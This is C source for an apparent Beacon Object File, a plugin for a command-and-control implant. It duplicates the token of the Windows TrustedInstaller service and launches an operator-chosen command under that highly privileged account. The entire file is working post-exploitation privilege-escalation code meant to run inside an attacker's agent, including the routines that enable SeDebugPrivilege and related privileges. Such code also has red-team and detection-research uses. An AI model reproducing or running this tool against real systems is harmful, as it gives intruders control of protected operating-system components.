/*
 * bof-elevate-trusted [command line]
 *
 * Duplicate the token of the running TrustedInstaller service and launch a
 * process with it.  TrustedInstaller runs as SYSTEM with a highly privileged
 * token and is the account used to modify protected Windows components.
 *
 * Requires administrative rights (SeDebugPrivilege helps).  The original
 * agent token is not modified; only the spawned process runs as
 * TrustedInstaller.  Default command: cmd.exe /c whoami /priv.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "prochunt.h"

typedef struct {
    DWORD pid;
} TI_CTX;

static int ci_equal(const char *a, const char *b)
{
    while (*a && *b) {
        char x = *a++, y = *b++;
        if (x >= 'A' && x <= 'Z') x += 32;
        if (y >= 'A' && y <= 'Z') y += 32;
        if (x != y) return 0;
    }
    return *a == *b;
}

static int find_ti(const bof_proc_entry *pe, void *vctx)
{
    TI_CTX *ctx = (TI_CTX *)vctx;
    if (ci_equal(pe->image, "TrustedInstaller.exe")) {
        ctx->pid = pe->pid;
        return 1;
    }
    return 0;
}

static void enable_priv(const char *name)
{
    HANDLE tok = NULL;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(),
                                   TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return;
    if (ADVAPI32$LookupPrivilegeValueA(NULL, name, &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ADVAPI32$AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
    }
    KERNEL32$CloseHandle(tok);
}

void go(char *args, int alen)
{
    datap parser;
    char *cmd = "";
    int clen = 0;
    char cmdline[2048];
    TI_CTX ctx;
    HANDLE hp = NULL, tok = NULL, primary = NULL;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;

    BeaconDataParse(&parser, args, alen);
    cmd = BeaconDataExtract(&parser, &clen);
    if (!cmd || !cmd[0]) cmd = "cmd.exe /c whoami /priv";
    bof_strncpy(cmdline, cmd, sizeof(cmdline));

    ctx.pid = 0;
    bof_enum_processes(find_ti, &ctx);
    if (!ctx.pid) {
        BeaconPrintf(CALLBACK_ERROR,
                     "TrustedInstaller.exe is not running; start the TrustedInstaller service first\n");
        return;
    }

    enable_priv("SeDebugPrivilege");
    enable_priv("SeAssignPrimaryTokenPrivilege");
    enable_priv("SeIncreaseQuotaPrivilege");

    hp = KERNEL32$OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, ctx.pid);
    if (!hp) {
        bof_error_win32("OpenProcess(TrustedInstaller)", KERNEL32$GetLastError(),
                        "administrative rights are required");
        bof_error_num("pid", ctx.pid);
        return;
    }
    if (!ADVAPI32$OpenProcessToken(hp, TOKEN_DUPLICATE | TOKEN_QUERY |
                                   TOKEN_ASSIGN_PRIMARY, &tok)) {
        bof_error_win32("OpenProcessToken(TrustedInstaller)",
                        KERNEL32$GetLastError(), "cannot open the service token");
        KERNEL32$CloseHandle(hp);
        return;
    }
    if (!ADVAPI32$DuplicateTokenEx(tok, MAXIMUM_ALLOWED, NULL,
                                   SecurityImpersonation, TokenPrimary,
                                   &primary)) {
        bof_error_win32("DuplicateTokenEx", KERNEL32$GetLastError(),
                        "cannot create a primary token");
        KERNEL32$CloseHandle(tok);
        KERNEL32$CloseHandle(hp);
        return;
    }

    bof_memzero(&si, sizeof(si));
    bof_memzero(&pi, sizeof(pi));
    si.cb = sizeof(si);
    si.lpDesktop = "winsta0\\default";

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ TrustedInstaller token ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] source PID: %lu\n", (unsigned long)ctx.pid);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] command   : %s\n", cmdline);

    if (ADVAPI32$CreateProcessAsUserA(primary, NULL, cmdline, NULL, NULL, FALSE,
            CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] started PID %lu as TrustedInstaller\n",
                     (unsigned long)pi.dwProcessId);
        KERNEL32$CloseHandle(pi.hThread);
        KERNEL32$CloseHandle(pi.hProcess);
    } else {
        DWORD err = KERNEL32$GetLastError();
        bof_error_win32("CreateProcessAsUser", err,
                        "enable SeAssignPrimaryTokenPrivilege/SeIncreaseQuotaPrivilege");
    }

    KERNEL32$CloseHandle(primary);
    KERNEL32$CloseHandle(tok);
    KERNEL32$CloseHandle(hp);
}
